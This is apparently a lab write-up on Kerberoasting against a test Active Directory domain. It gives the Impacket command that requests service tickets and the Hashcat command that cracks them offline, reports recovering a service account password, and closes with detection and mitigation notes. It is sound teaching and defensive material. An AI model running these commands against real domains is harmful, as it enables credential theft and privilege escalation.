# Kerberoasting Attack

Kerberoasting targets service accounts that have Service Principal Names (SPNs) registered in Active Directory. Any authenticated domain user can request a Kerberos service ticket for these accounts, and the ticket is encrypted with the service account's password hash — meaning it can be cracked offline.

---

&nbsp;

## Request the Service Ticket

We use Impacket to request a Kerberos service ticket for any account with an SPN registered in the domain.

```bash
impacket-GetUserSPNs corp.local/j.smith:Welcome1 -dc-ip 192.168.91.129 -request -outputfile kerberoast.txt
```

The `-request` flag automatically requests the ticket and the `-outputfile` flag saves the hash for cracking.

&nbsp;

![Kerberoast Hash](../screenshots/kerberoasted.png)

&nbsp;

The `sqlservice` account was identified with the SPN `MSSQLSvc/corp.local:1433` and its ticket hash was successfully retrieved.

---

&nbsp;

## Crack the Hash

We use Hashcat to crack the Kerberos TGS-REP hash offline against the rockyou wordlist.

```bash
hashcat -m 13100 kerberoast.txt /usr/share/wordlists/rockyou.txt
```

The `-m` argument specifies the hash type — `13100` is for Kerberos 5 TGS-REP hashes (etype 23), which is what Kerberoasting produces.

&nbsp;

![Hashcat Cracked](../screenshots/hashcat-rockyou-hash.png)

&nbsp;

The password for the `sqlservice` account was successfully recovered in plaintext.

---

&nbsp;

## Results

With the cracked service account password, an attacker can authenticate as that service account, potentially accessing sensitive systems or escalating privileges further within the domain.

## Detection
**MITRE ATT&CK:** T1558.003

- Event ID 4769 — abnormal volume of TGS requests from a single workstation

- Ticket encryption type matters: RC4 (0x17) cracks cheap, AES (0x12) resists offline guessing

## Mitigation
- gMSA or 25+ char random passwords on all SPN-registered accounts

- Rotate service account credentials regularly